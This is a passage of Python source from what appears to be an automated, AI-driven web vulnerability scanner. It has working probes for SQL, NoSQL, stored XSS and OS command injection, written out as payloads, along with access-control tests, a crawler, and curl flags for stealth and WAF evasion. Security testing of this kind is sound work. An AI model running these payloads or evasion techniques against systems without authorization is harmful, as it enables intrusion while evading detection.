        "MSSQL": ["unclosed quotation mark", "microsoft ole db provider", "odbc sql server driver",
                  "microsoft sql native client", "incorrect syntax near",
                  "system.data.sqlclient.sqlexception"],
        "Oracle": ["ora-01756", "ora-00933", "ora-00921", "ora-00936", "ora-00917", "oracle error",
                   "quoted string not properly terminated"],
        "SQLite": ["sqlite3::", "sqlite_error", "sqlite3.operationalerror", "sqlitemanager",
                   "unrecognized token:"],
    }

    _CSRF_TOKEN_MARKERS = (
        'csrf', '_token', 'authenticity_token', 'csrfmiddlewaretoken',
        '__requestverificationtoken', 'antiforgery', 'xsrf', 'csrf_token',
    )

    _SENSITIVE_PATH_MARKERS = (
        "admin", "administrator", "/config", "dashboard", "/manage", "phpmyadmin",
        "wp-admin", "superuser", "/console", "internal", "/backup", "/sysadmin",
    )

    _WEB_AUDIT_CAT_MAP = {
        "cmdi": "rce", "command_injection": "rce", "os_command_injection": "rce",
        "sqli": "sqli", "nosqli": "nosqli", "xss": "xss", "stored_xss": "xss",
        "lfi": "lfi", "rfi": "lfi", "ssti": "ssti", "ssrf": "ssrf", "xxe": "xxe",
        "open_redirect": "open_redirect", "redirect": "open_redirect",
        "crlf": "crlf", "headers": "headers", "security_headers": "headers",
        "cors": "cors", "csrf": "csrf", "idor": "idor", "jwt": "jwt",
    }

    def _tool_sqli_test(self, args: dict) -> tuple[bool, str]:
        """Native SQL-injection detector: error-based, boolean-based AND time-based
        blind — no sqlmap required, and a fast first pass before the heavy tool.

        Error-based: a syntax-breaking quote surfaces a DB error absent from the
        baseline (and the engine is fingerprinted). Boolean-based: TRUE condition
        matches the baseline page while FALSE diverges. Time-based: an engine-specific
        SLEEP delays the response ~5s, re-confirmed to defeat network jitter.
        Auth-aware (rides the session). Args: url, param, method(GET/POST), data.
        """
        import urllib.parse as _up
        import time as _t
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        request_method = str(args.get("method") or ("POST" if args.get("data") else "GET")).upper()
        is_body = request_method != "GET"
        extra_data = str(args.get("data", ""))
        base, param, bval = self._pick_param(url, args)
        if not param:
            return False, ("ERROR: sqli_test needs a parameter (?param=value in url, or param=...). "
                           "Use crawl_and_extract_params to find params first.")
        if self._is_anti_csrf_param(param):
            return True, (f"[*] Skipping SQLi test on '{param}': it is an anti-CSRF/session token, not a "
                          f"data parameter. Errors near it come from the page itself, not injection "
                          f"(this avoids the classic user_token false positive).")
        if is_body:
            bval = self._param_baseline(url, param, args)

        def fetch(payload: str) -> str:
            out, _, _ = self._send_param_request(
                url, param, payload, args, include_response_headers=False,
                follow=False, timeout=15)
            return out or ""

        def timed(payload: str) -> float:
            if is_body:
                body = self._mutate_request_body(extra_data, param, payload)
                el, _ = self._timed_request(
                    url, method=request_method, data=body, headers=args.get("headers"))
            else:
                el, _ = self._timed_request(self._inject_get(base, param, payload))
            return el

        baseline = fetch(bval)
        base_engine = self._identify_sql_error(baseline)  # baseline should have NO SQL error

        # ── 1) Error-based ──
        for q in ["'", '"', "')", "';", "`", "\\", "'||'"]:
            body = fetch(bval + q)
            engine = self._identify_sql_error(body)
            if engine and not base_engine:
                return True, self._truncate(
                    f"[!!!] SQL INJECTION (error-based) CONFIRMED — {engine} error triggered by "
                    f"'{q}' in param '{param}'.\nURL: {base} [param={param}]\n\nEvidence:\n"
                    + "\n".join(l for l in body.splitlines() if self._identify_sql_error(l))[:400])

        # ── 2) Boolean-based (confirmed with a 2nd constant pair; WAF/error pages rejected) ──
        # TRUE should look like baseline; FALSE should diverge. A single divergence can be a
        # rate-limit/error page served to the FALSE probe, so we REQUIRE the pattern to reproduce
        # with a different constant pair AND reject responses that look like a WAF/block page.
        def _bool_hit(tp: str, fp: str):
            r_t = fetch(tp)
            r_f = fetch(fp)
            if not r_t or not r_f:
                return None
            if self._looks_like_block(r_t) or self._looks_like_block(r_f):
                return None
            stb = self._len_ratio(r_t, baseline)   # TRUE vs baseline → high
            stf = self._len_ratio(r_t, r_f)        # TRUE vs FALSE → low
            if stb >= 0.95 and stf <= 0.85 and abs(len(r_t) - len(r_f)) > 40:
                return (stb, stf, abs(len(r_t) - len(r_f)))
            return None

        bool_sets = [
            ((f"{bval}' AND '1'='1", f"{bval}' AND '1'='2"), (f"{bval}' AND '7'='7", f"{bval}' AND '7'='8")),
            ((f'{bval}" AND "1"="1', f'{bval}" AND "1"="2'), (f'{bval}" AND "7"="7', f'{bval}" AND "7"="8')),
            ((f"{bval} AND 1=1", f"{bval} AND 1=2"), (f"{bval} AND 7=7", f"{bval} AND 7=8")),
            ((f"{bval}') AND ('1'='1", f"{bval}') AND ('1'='2"), (f"{bval}') AND ('7'='7", f"{bval}') AND ('7'='8")),
        ]
        for (t_pl, f_pl), (t2, f2) in bool_sets:
            h1 = _bool_hit(t_pl, f_pl)
            if not h1:
                continue
            h2 = _bool_hit(t2, f2)   # must reproduce with DIFFERENT constants
            if not h2:
                continue
            return True, self._truncate(
                f"[!!!] SQL INJECTION (boolean-based blind) CONFIRMED in param '{param}'.\n"
                f"TRUE≈baseline (sim {h1[0]:.2f}), FALSE diverges (sim {h1[1]:.2f}, Δlen {h1[2]}); "
                f"reproduced with a 2nd constant pair (Δlen {h2[2]}).\n"
                f"Payloads: {t_pl!r} vs {f_pl!r}\nURL: {base} [param={param}]")

        # ── 3) Time-based blind (re-confirmed) ──
        base_t = timed(bval)
        sleepers = [
            f"{bval}' AND SLEEP(5)-- -", f"{bval}' AND SLEEP(5)#", f"{bval} AND SLEEP(5)",
            f"{bval}') AND SLEEP(5)-- -", f"{bval}';WAITFOR DELAY '0:0:5'--",
            f"{bval}' || pg_sleep(5)-- -", f"{bval}') OR pg_sleep(5)--",
        ]
        for pl in sleepers:
            t1 = timed(pl)
            if t1 - max(base_t, 0) >= 4.0 and t1 >= 4.5:
                t2 = timed(pl)  # re-confirm to defeat jitter
                if t2 >= 4.5:
                    return True, self._truncate(
                        f"[!!!] SQL INJECTION (time-based blind) CONFIRMED in param '{param}'.\n"
                        f"SLEEP(5) delayed the response to {t1:.1f}s / {t2:.1f}s (baseline {base_t:.1f}s).\n"
                        f"Payload: {pl!r}\nURL: {base} [param={param}]")

        return True, (f"[*] No SQLi confirmed (error/boolean/time) for param '{param}' at {base}. "
                      f"Consider sqlmap_url for deeper testing.")

    def _tool_nosqli_test(self, args: dict) -> tuple[bool, str]:
        """NoSQL injection detector (MongoDB & friends) — an entire class the SQL
        tools miss. Tests operator injection via query-string bracket syntax
        (``param[$ne]=x``, ``param[$gt]=``, ``param[$regex]=``) and a JSON body
        ``{"param":{"$ne":null}}``, and looks for (a) an auth/logic bypass — the
        operator response diverging from a benign baseline, especially a 200 where
        the baseline was 401/403 — or (b) a NoSQL driver error. Auth-aware.
        Args: url, param, method, data.
        """
        import urllib.parse as _up
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        base, param, bval = self._pick_param(url, args)
        if not param:
            return False, "ERROR: nosqli_test needs a parameter (?param=value or param=...)."
        method = str(args.get("method") or ("POST" if args.get("data") else "GET")).upper()
        if method != "GET":
            bval = self._param_baseline(url, param, args)
            baseline_body = self._mutate_request_body(str(args.get("data") or ""), param, bval)
            b_out, b_err, _ = self._curl(
                url, method=method, data=baseline_body, headers=args.get("headers"),
                include_response_headers=True, follow=False, timeout=15)
            b_resp = b_out or b_err or ""
        else:
            # Baseline (benign value) — capture status + body.
            b_out, b_err, _ = self._curl(self._inject_get(base, param, bval),
                                         include_response_headers=True, follow=False, timeout=15)
            b_resp = b_out or b_err or ""

        bm = re.search(r'http/\d(?:\.\d)?\s+(\d{3})', b_resp, re.I)
        b_status = bm.group(1) if bm else "0"
        b_body = b_resp.split("\r\n\r\n", 1)[-1]

        def _op_url(k: str, v: str) -> str:
            # Replace the plain `param=...` with the operator form `param[$ne]=...` (remove the
            # original so the app actually evaluates the operator, not both).
            sp = _up.urlsplit(base)
            pairs = [(pk, pv) for pk, pv in _up.parse_qsl(sp.query, keep_blank_values=True) if pk != param]
            pairs.append((k, v))
            return _up.urlunsplit((sp.scheme, sp.netloc, sp.path,
                                   _up.urlencode(pairs, quote_via=_up.quote), sp.fragment))

        # Operator payloads via bracket syntax on the query string.
        operator_variants = [
            (f"{param}[$ne]", bval),
            (f"{param}[$ne]", ""),
            (f"{param}[$gt]", ""),
            (f"{param}[$regex]", ".*"),
        ]
        larger_hits = []   # (operator, size) — a bare size-diff is weak (the operator form drops the
                           # real param, so a non-Mongo app may just return a default listing); require
                           # >=2 operators to reproduce before reporting, and never as high severity.
        for k, v in operator_variants:
            if method != "GET":
                continue
            out, err, _ = self._curl(_op_url(k, v), include_response_headers=True, follow=False, timeout=15)
            resp = out or err or ""
            m = re.search(r'http/\d(?:\.\d)?\s+(\d{3})', resp, re.I)
            status = m.group(1) if m else "0"
            body = resp.split("\r\n\r\n", 1)[-1]
            if any(s in body.lower() for s in self._NOSQL_ERROR_SIGNATURES):
                return True, self._truncate(
                    f"[!!!] NoSQL INJECTION (error-based) — driver error from operator '{k}'.\n"
                    f"Param: {param}  URL: {base}\n\n{body[:400]}")
            # Auth/logic bypass: benign was blocked but the operator gets through (strong signal).
            if b_status in ("401", "403") and status == "200" and len(body) > 64 \
                    and not self._looks_like_block(body):
                return True, self._truncate(
                    f"[!!!] NoSQL INJECTION (auth/logic bypass) — operator '{k}' returned HTTP 200 "
                    f"where the benign value returned {b_status}.\nParam: {param}  URL: {base}")
            # Larger/different dataset — collect; confirm only if MULTIPLE operators reproduce it.
            if status == "200" and b_status == "200" and not self._looks_like_block(body) \
                    and self._len_ratio(body, b_body) < 0.6 and len(body) > len(b_body) + 200:
                larger_hits.append((k, len(body)))
        if len(larger_hits) >= 2:
            ops = ", ".join(k for k, _ in larger_hits)
            return True, self._truncate(
                f"[low] NoSQL injection LIKELY (tentative) — {len(larger_hits)} operators ({ops}) each "
                f"returned a substantially larger result than the baseline ({b_status}/{len(b_body)}B), "
                f"suggesting the query filter was bypassed. Confirm manually (operator vs a non-existent "
                f"value).\nParam: {param}  URL: {base}")

        # JSON body operator injection (for JSON APIs).
        for jbody in (f'{{"{param}":{{"$ne":null}}}}', f'{{"{param}":{{"$gt":""}}}}'):
            request_headers = dict(args.get("headers") or {})
            request_headers["Content-Type"] = "application/json"
            out, err, _ = self._curl(url, method=method if method != "GET" else "POST", data=jbody,
                                     headers=request_headers,
                                     include_response_headers=True, follow=False, timeout=15)
            resp = out or err or ""
            body = resp.split("\r\n\r\n", 1)[-1]
            if any(s in body.lower() for s in self._NOSQL_ERROR_SIGNATURES):
                return True, self._truncate(
                    f"[!!!] NoSQL INJECTION (JSON operator, error-based) — {param} $ne/$gt triggered a "
                    f"driver error.\nURL: {url}\n\n{body[:400]}")

        return True, f"[*] No NoSQL injection signal for param '{param}' at {base}."

    def _tool_stored_xss_test(self, args: dict) -> tuple[bool, str]:
        """Two-step STORED (persistent) XSS test — the class ``xss_test`` (reflected
        only) cannot see.

        Step 1: inject uniquely-tagged, tag-bearing payloads into ``param`` at the
        injection endpoint (POST by default — comments/profiles/messages), carrying
        the authenticated session via ``_curl``.
        Step 2: fetch OTHER pages (an explicit ``check_url``, else the endpoint's own
        GET view, the site root, and pages already discovered in the KB) and confirm
        a payload comes back VERBATIM (tag intact, not entity-encoded) on a request
        that did not itself carry the payload → the value was stored and is served
        unescaped to other users.

        Args: url, param, method(POST), data(extra body, "a=1&b=2"), check_url(optional).
        """
        import urllib.parse as _up
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        param = re.sub(r'[^A-Za-z0-9_.\-\[\]]', '', str(args.get("param", "")))[:120]
        if not param:
            return False, "ERROR: stored_xss_test needs a 'param' (the field that gets stored)."
        method = str(args.get("method", "POST")).upper()
        extra = str(args.get("data", ""))

        import uuid as _uuid
        canary = f"sx{_uuid.uuid4().hex[:10]}"
        # Tag-bearing payloads: their verbatim presence in a page body proves the
        # markup survived unescaped (an encoded store would render &lt;script&gt;…).
        payloads = [
            f"<script>/*{canary}*/</script>",
            f'"><svg onload="/*{canary}*/">',
            f'<img src=x onerror="/*{canary}*/">',
            f"'><b>{canary}</b>",
        ]

        # ── Step 1: inject each payload (authenticated via _curl) ──
        for p in payloads:
            if method == "GET":
                inj = self._set_url_param(url, param, _up.quote(p, safe=""), encode=False)
                self._curl(inj, include_response_headers=False, follow=True, timeout=15)
            else:
                body = f"{param}={_up.quote(p)}"
                if extra:
                    body += f"&{extra}"
                self._curl(url, method=method, data=body, include_response_headers=False,
                           follow=True, timeout=15)

        # ── Step 2: build the list of pages to check for persistence ──
        candidates = []
        check_url = self._validate_url(args.get("check_url", "")) if args.get("check_url") else ""
        if check_url:
            candidates.append(check_url)
        candidates.append(url.split("?")[0])          # the endpoint's own GET view
        tgt = self._get_target()
        if tgt:
            candidates.append(tgt if tgt.startswith("http") else "http://" + tgt)
        try:
            if self._engine_ref and hasattr(self._engine_ref, "kb"):
                for u in self._engine_ref.kb.urls_discovered:
                    base = u.split("?")[0]
                    if base not in candidates:
                        candidates.append(base)
                    if len(candidates) >= 8:
                        break
        except Exception:
            pass
        # de-dup, keep order
        seen, uniq = set(), []
        for c in candidates:
            if c and c not in seen:
                seen.add(c)
                uniq.append(c)

        # ── Verify: a payload must appear VERBATIM on a fetched (payload-free) page ──
        for cand in uniq:
            out, err, _ = self._curl(cand, include_response_headers=True, follow=True, timeout=15)
            resp = out or err or ""
            parts = resp.split("\r\n\r\n", 1)
            headers = parts[0].lower() if parts else ""
            page = parts[1] if len(parts) > 1 else resp
            is_html = ("text/html" in headers or "application/xhtml" in headers
                       or "content-type" not in headers)
            if not is_html:
                continue
            for p in payloads:
                if p in page:
                    return True, self._truncate(
                        f"[!!!] STORED XSS CONFIRMED (persistent)!\n"
                        f"Injected at: {method} {url} (param '{param}')\n"
                        f"Renders UNESCAPED at: {cand}\n"
                        f"Payload: {p}\n"
                        f"Canary: {canary}\n"
                        f"Impact: executes in every visitor's browser (session theft, account takeover).")
            # Weaker signal: canary persisted but was encoded (HTML injection blocked)
            if canary in page:
                return True, self._truncate(
                    f"[!] Stored INPUT persisted but appears ESCAPED at {cand} "
                    f"(canary '{canary}' present, markup neutralised). Not exploitable as XSS; "
                    f"try context-specific payloads (attribute/JS/URL context).")
        return True, (f"[*] Stored XSS not confirmed for param '{param}' at {url}. "
                      f"Canary '{canary}' did not surface on {len(uniq)} checked page(s). "
                      f"If the value renders on a page behind another action, pass check_url=THAT_PAGE.")

    def _tool_cmdi_test(self, args: dict) -> tuple[bool, str]:
        """Native OS command-injection detector — time-based (engine-agnostic
        ``sleep``) and marker/echo based — no commix required. Auth-aware.
        Args: url, param, method, data.
        """
        import urllib.parse as _up
        import uuid as _uuid
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        request_method = str(args.get("method") or ("POST" if args.get("data") else "GET")).upper()
        is_body = request_method != "GET"
        extra_data = str(args.get("data", ""))
        base, param, bval = self._pick_param(url, args)
        if not param:
            return False, "ERROR: cmdi_test needs a parameter (?param=value or param=...)."
        if is_body:
            bval = self._param_baseline(url, param, args)

        def _get_url(payload: str) -> str:
            # Payloads carrying a PRE-ENCODED separator (e.g. "%0a" newline) must reach the server
            # verbatim — routing them through _inject_get would re-quote '%'→'%25' and the newline
            # separator would never materialise. Keep '%' safe for those; encode plain payloads once.
            if "%" in payload:
                return self._set_url_param(base, param, payload, encode=False)
            return self._inject_get(base, param, payload)

        def _post_body(payload: str) -> str:
            # Keep '%' unescaped so a pre-encoded "%0a" survives into the body; everything else quoted.
            return self._mutate_request_body(extra_data, param, payload)

        def timed(payload: str) -> float:
            if is_body:
                el, _ = self._timed_request(
                    url, method=request_method, data=_post_body(payload),
                    headers=args.get("headers"))
            else:
                el, _ = self._timed_request(_get_url(payload))
            return el

        def fetch(payload: str) -> str:
            if is_body:
                out, _, _ = self._send_param_request(
                    url, param, payload, args, include_response_headers=False,
                    follow=False, timeout=15)
            else:
                out, _, _ = self._curl(_get_url(payload),
                                       include_response_headers=False, follow=False, timeout=15)
            return out or ""

        # ── Marker/echo based (in-band): unique token echoed back proves execution ──
        canary = _uuid.uuid4().hex[:12]
        marker_payloads = [
            f"{bval};echo {canary}", f"{bval}|echo {canary}", f"{bval}&&echo {canary}",
            f"{bval}`echo {canary}`", f"{bval}$(echo {canary})", f"{bval}%0aecho {canary}",
        ]
        for pl in marker_payloads:
            body = fetch(pl)
            # The literal canary must appear WITHOUT the surrounding "echo " command text
            # (else it's just reflection of our input, not execution).
            if canary in body and f"echo {canary}" not in body:
                return True, self._truncate(
                    f"[!!!] COMMAND INJECTION CONFIRMED (in-band) in param '{param}'.\n"
                    f"Injected `echo {canary}`; output '{canary}' returned WITHOUT the command text "
                    f"(proves execution).\nPayload: {pl!r}\nURL: {base} [param={param}]")

        # ── Time-based blind: sleep delays the response, re-confirmed against a FRESH control ──
        base_t = timed(bval)
        sleepers = [
            f"{bval};sleep 5", f"{bval}|sleep 5", f"{bval}&&sleep 5", f"{bval}`sleep 5`",
            f"{bval}$(sleep 5)", f"{bval}%0asleep 5", f"{bval}& ping -n 6 127.0.0.1",
        ]
        for pl in sleepers:
            t1 = timed(pl)
            if t1 - max(base_t, 0) >= 4.0 and t1 >= 4.5:
                # Re-confirm with a FRESH control AND the slow payload; the DELTA (slow - control)
                # must persist, so a one-off latency spike on a loaded/jittery target cannot pass.
                c2 = timed(bval)
                t2 = timed(pl)
                if t2 >= 4.5 and (t2 - max(c2, 0)) >= 4.0:
                    return True, self._truncate(
                        f"[!!!] COMMAND INJECTION CONFIRMED (time-based blind) in param '{param}'.\n"
                        f"`sleep 5` delayed the response to {t1:.1f}s then {t2:.1f}s over fresh controls "
                        f"({base_t:.1f}s / {c2:.1f}s).\nPayload: {pl!r}\nURL: {base} [param={param}]")

        return True, f"[*] No command injection confirmed for param '{param}' at {base}."

    def _tool_access_control_test(self, args: dict) -> tuple[bool, str]:
        """Broken Access Control / privilege-escalation test across identities.

        Compares how the SAME privileged endpoints respond to different privilege
        levels — the authorization dimension that per-request tools (idor_test,
        api_bola) only sample. Two modes, combinable:
          • anonymous vs current session  → detects MISSING authentication (a
            privileged page reachable with no/low session).
          • low_cookies vs high_cookies   → detects VERTICAL privilege escalation
            (a low-priv session receiving the high-priv session's content).

        Args: urls / url (space/comma list; else sensitive URLs from the KB),
              low_cookies, high_cookies ("k=v; k2=v2"). With none given, low defaults
              to the current authenticated session and it is compared to anonymous.
        """
        urls = []
        raw = args.get("urls") or args.get("url") or ""
        if raw:
            for u in re.split(r'[\s,]+', str(raw)):
                v = self._validate_url(u)
                if v:
                    urls.append(v)
        if not urls:
            urls = self._sensitive_urls_from_kb()
        if not urls:
            return True, ("[*] access_control_test: no URLs to test. Pass urls=... or run "
                          "crawl_and_extract_params/gobuster_dir first so privileged paths are in the KB.")

        low_cookie = str(args.get("low_cookies", "")).strip()
        if not low_cookie and self._auth_cookies:
            low_cookie = "; ".join(f"{k}={v}" for k, v in self._auth_cookies.items())
        high_cookie = str(args.get("high_cookies", "")).strip()

        findings, rows = [], []
        for url in urls[:12]:
            sensitive = self._is_sensitive_path(url)
            anon = self._fetch_identity(url, "")
            low = self._fetch_identity(url, low_cookie) if low_cookie else None
            high = self._fetch_identity(url, high_cookie) if high_cookie else None

            def _reachable(r):
                return r and r[0] == "200" and not r[2] and r[1] > 256

            row = f"  {url}\n     anon={anon[0]}/{anon[1]}B{' (login/deny)' if anon[2] else ''}"
            if low:
                row += f"   low={low[0]}/{low[1]}B{' (login/deny)' if low[2] else ''}"
            if high:
                row += f"   high={high[0]}/{high[1]}B{' (login/deny)' if high[2] else ''}"
            rows.append(row)

            def _similar(r1, r2):
                return abs(r1[1] - r2[1]) <= max(64, int(0.1 * max(r1[1], r2[1], 1)))

            # (1) Anonymous reaches a privileged resource. A public page returns 200 to EVERYONE,
            # so this is only a finding when we can show the resource is otherwise gated: if we have
            # an authenticated session and anon gets the SAME substantive content as it, the auth gate
            # does nothing → high. Without a session to compare, report INFO (needs a session), never
            # a bare high off the path name alone.
            if sensitive and _reachable(anon):
                if low and _reachable(low) and _similar(anon, low):
                    findings.append(
                        f"[high] BROKEN ACCESS CONTROL — anonymous user receives the SAME privileged "
                        f"content as the authenticated session at {url} "
                        f"(anon {anon[1]}B ≈ session {low[1]}B); the auth gate is not enforced.")
                elif not low and not high:
                    # Narrowed markers (admin/dashboard/console/…) + a substantive, non-login 200 to an
                    # anonymous request is a high-risk signal on its own; rated medium because we cannot
                    # prove the page isn't intentionally public without an authenticated view to compare.
                    findings.append(
                        f"[medium] BROKEN ACCESS CONTROL (likely) — anonymous user receives a substantive "
                        f"HTTP 200 ({anon[1]}B, not a login/deny page) at privileged endpoint {url}. "
                        f"Provide a session (set_auth/login) to confirm, but an admin-named page served with "
                        f"no authentication is high-risk.")
            # (2) Low-priv sees the same privileged content as high-priv AND anon CANNOT → vertical
            # privilege escalation (low shouldn't get high-only content). If anon reaches the same
            # content too, it's just a shared/public page, not priv-esc.
            if sensitive and _reachable(low) and _reachable(high) and _similar(low, high):
                if not _reachable(anon):
                    findings.append(
                        f"[high] PRIVILEGE ESCALATION — low-privilege session gets the same privileged "
                        f"content as the high-privilege session at {url} (sizes {low[1]}≈{high[1]}), while "
                        f"anonymous access is blocked.")
                # if anon also reaches it, the page is effectively public → not reported

        out = []
        if findings:
            out.append("[!!!] ACCESS CONTROL ISSUES:")
            out.extend(f"  {x}" for x in dict.fromkeys(findings))
        else:
            out.append("[*] No broken-access-control signal across the tested identities.")
        out.append("\nIdentity matrix (status/bytes):")
        out.extend(rows)
        return True, self._truncate("\n".join(out))

    def _tool_crawl_and_extract_params(self, args: dict) -> tuple[bool, str]:
        """Deterministic, authenticated crawler that builds the real testable attack
        surface — the piece the LLM used to have to improvise by eyeballing raw HTML
        one page at a time (and the reason the supervisor had to ban the invented
        ``crawl_and_extract_params`` name). Now it is a real tool.

        BFS over same-host links using the auth-aware ``_curl`` (so it walks the
        AUTHENTICATED app when a session is set), extracts forms + query parameters
        from every page, folds in historical URLs from ``waybackurls`` when present,
        and feeds all of it through the engine's proven ``_extract_knowledge`` so the
        exploitation phase gets a concrete param inventory instead of guesses.
        Static assets and logout/delete links are skipped so the crawl neither wastes
        budget nor destroys its own session.
        """
        import urllib.parse as _up
        start = self._validate_url(args.get("url", "")) or self._get_target()
        if not start:
            return False, "ERROR: no URL/target to crawl"
        if not start.startswith("http"):
            start = "http://" + start
        try:
            max_pages = int(args.get("max_pages", 25))
        except (TypeError, ValueError):
            max_pages = 25
        max_pages = max(1, min(max_pages, 60))
        host = _up.urlparse(start).netloc

        seen, frontier, crawled = set(), [start], 0
        param_urls, forms = set(), set()

        def _keep(u: str) -> bool:
            low = u.lower()
            if any(low.split("?")[0].endswith(e) for e in self._CRAWL_SKIP_EXT):
                return False
            if any(a in low for a in self._CRAWL_AVOID):
                return False
            return _up.urlparse(u).netloc == host

        while frontier and crawled < max_pages:
            u = frontier.pop(0)
            if u in seen or not _keep(u):
                continue
            seen.add(u)
            out, err, _ = self._curl(u, include_response_headers=False, follow=True, timeout=15)
            body = out or ""
            crawled += 1
            if not body:
                continue
            # Feed the FULL page to the shared extractor (forms/params/links → KB).
            try:
                if self._engine_ref and hasattr(self._engine_ref, "_extract_knowledge"):
                    self._engine_ref._extract_knowledge("crawl_and_extract_params", {}, body)
            except Exception as _e:
                logger.debug(f"[crawl] ingest failed: {_e}")
            if "?" in u:
                param_urls.add(u)
            # Discover new links + forms
            for m in re.finditer(r"""(?:href|action)=["']([^"'#\s]+)["']""", body, re.I):
                link = _up.urljoin(u, m.group(1))
                link = link.split("#")[0]
                if "?" in link and _keep(link):
                    param_urls.add(link)
                if link not in seen and _keep(link) and len(seen) + len(frontier) < max_pages * 4:
                    frontier.append(link)
            for fm in re.finditer(r'<form\b([^>]*)>(.*?)</form>', body, re.I | re.S):
                attrs, inner = fm.group(1), fm.group(2)
                am = re.search(r'action=["\']([^"\']*)["\']', attrs, re.I)
                mm = re.search(r'method=["\']([^"\']*)["\']', attrs, re.I)
                action = _up.urljoin(u, (am.group(1) if am else u))
                method = (mm.group(1).upper() if mm and mm.group(1) else "GET")
                names = re.findall(
                    r'<(?:input|select|textarea)\b[^>]*\bname=["\']([^"\']+)["\']', inner, re.I)
                if names:
                    forms.add(f"{method} {action}  [{', '.join(dict.fromkeys(names))}]")
                    if method == "GET" and names:
                        # Turn GET-form fields into concrete testable URLs.
                        q = "&".join(f"{n}=1" for n in dict.fromkeys(names))
                        param_urls.add(f"{action.split('?')[0]}?{q}")

        # Fold in historical parameterized URLs from waybackurls (best-effort).
        try:
            wb, _, _ = self._ssh(
                f"echo {self._sanitize_shell_arg(host)} | waybackurls 2>/dev/null "
                f"| grep '?' | head -80", timeout=30)
            for line in (wb or "").splitlines():
                line = line.strip()
                if line and host in line and _keep(line):
                    param_urls.add(line)
        except Exception:
            pass

        # Persist param URLs to the KB directly too (authoritative, untruncated).
        try:
            if self._engine_ref and hasattr(self._engine_ref, "kb"):
                kb = self._engine_ref.kb
                for pu in param_urls:
                    pu = _normalize_url(pu)
                    if pu not in kb.urls_discovered:
                        kb.urls_discovered.append(pu)
                    base = pu.split("?")[0]
                    for pn, pv in re.findall(r'[?&](\w+)=([^&"\'<>\s]*)', pu):
                        pe = f"{base}?{pn}={pv}"
                        if pe not in kb.parameters_found:
                            kb.parameters_found.append(pe)
        except Exception as _e:
            logger.debug(f"[crawl] kb persist failed: {_e}")

        lines = [f"[*] Crawled {crawled} page(s) on {host} "
                 f"({'authenticated' if self._auth_cookies or self._auth_headers else 'unauthenticated'})."]
        if forms:
            lines.append(f"\nFORMS ({len(forms)}):")
            lines.extend(f"  {f}" for f in list(forms)[:20])
        if param_urls:
            lines.append(f"\nPARAM URLs ({len(param_urls)}) — test these with sqlmap_url/xss_test/lfi_test/etc.:")
            lines.extend(f"  {u}" for u in sorted(param_urls)[:40])
        if not forms and not param_urls:
            lines.append("No forms or parameterized URLs discovered — try gobuster_dir first, or a deeper max_pages.")
        return True, self._truncate("\n".join(lines))

    def _curl(
        self,
        url: str,
        *,
        method: Optional[str] = None,
        data: Optional[str] = None,
        headers: Optional[dict] = None,
        extra: str = "",
        post_pipe: str = "",
        follow: bool = True,
        include_response_headers: bool = True,
        head: bool = False,
        timeout: int = 15,
        use_http2: bool = True,
        use_auth: bool = True,
        use_waf: bool = True,
        use_stealth: bool = True,
        silent: bool = True,
    ) -> tuple[str, str, int]:
        """Central authenticated curl builder — the single entry point for every
        HTTP request the web handlers make over SSH.

        WHY: previously each handler hand-wrote its own ``curl`` string and only
        ~15/84 of them carried the session cookie / auth headers, so the majority
        of web tests (xss, sqli, csrf, cors, lfi, ssrf, open-redirect, headers…)
        silently ran UNAUTHENTICATED even after ``set_auth``/``login`` — missing
        everything behind a login, which is where most real-world bugs live.

        This helper injects, for EVERY request:
          - the session cookie jar (``self._auth_cookies``)
          - custom auth headers (``self._auth_headers``, e.g. Bearer tokens)
          - HTTP/2 when the target supports it
          - WAF-evasion flags/headers once a WAF has been fingerprinted
        while still letting a caller opt out (``use_auth=False`` for the
        unauthenticated baseline half of a differential test).

        ``extra`` is a trusted, caller-supplied literal flag string (e.g.
        ``"--max-redirs 0"``) placed before the URL; ``post_pipe`` is a trusted
        literal appended AFTER the URL (e.g. ``"| head -200"``) for handlers that
        cap output at the source. The URL and any ``data``/``headers`` values are
        always shell-escaped. Returns ``(stdout, stderr, exit_code)`` like
        :meth:`_ssh`.
        """
        if not url:
            return "", "ERROR: empty URL", 1
        cmd = "curl"
        if silent:
            cmd += " -s"
        if head:
            cmd += " -I"
        elif include_response_headers:
            cmd += " -i"
        if follow:
            cmd += " -L"
        if method and method.upper() != "GET":
            cmd += f" -X {method.upper()}"
        if data is not None:
            cmd += f" -d {self._sanitize_shell_arg(data)}"
        if headers:
            for k, v in headers.items():
                cmd += f" -H {self._sanitize_shell_arg(f'{k}: {v}')}"
        if use_stealth:
            cmd += self._stealth_flags()
        if use_auth:
            cmd += self._get_cookie_flag() + self._get_auth_header_flags()
        if use_waf:
            cmd += self._get_waf_curl_flags()
        if use_http2:
            cmd += self._get_http2_flag(url)
        if extra:
            cmd += f" {extra}"
        cmd += f" {self._sanitize_shell_arg(url)}"
        if post_pipe:
            cmd += f" {post_pipe}"
        result = self._ssh(cmd, timeout=timeout)
        # Feed the RAW response (headers included) to the WAF detector so header-only
        # fingerprints (cf-ray, x-iinfo, server: cloudflare) are caught deterministically
        # — the engine's body-only analysis missed Cloudflare entirely on ginandjuice.
        try:
            if (include_response_headers or head) and result and result[0]:
                waf = self._get_waf()
                if waf:
                    waf.analyze_response(result[0])
        except Exception:
            pass
        return result

    def _stealth_flags(self) -> str:
        """Baseline stealth on EVERY request (deterministic, not AI-driven) so the scan
        blends in with normal browser traffic instead of being flagged by a WAF on
        sight. Rotates a real Chrome/Firefox/Safari UA and sends the Accept /
        Accept-Language / Sec-Fetch headers a real browser sends. WAF-specific evasion
        (tamper, IP-spoof headers, encodings) is layered ON TOP via _get_waf_curl_flags
        once a WAF is actually fingerprinted."""
        import random
        ua = random.choice(self._REAL_USER_AGENTS)
        parts = [
            f"-A {self._sanitize_shell_arg(ua)}",
            "-H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8'",
            "-H 'Accept-Language: en-US,en;q=0.9'",
            "-H 'Sec-Fetch-Dest: document'",
            "-H 'Sec-Fetch-Mode: navigate'",
            "-H 'Sec-Fetch-Site: none'",
            "-H 'Sec-Fetch-User: ?1'",
            "-H 'Upgrade-Insecure-Requests: 1'",
        ]
        return " " + " ".join(parts)

    def _get_target(self) -> str:
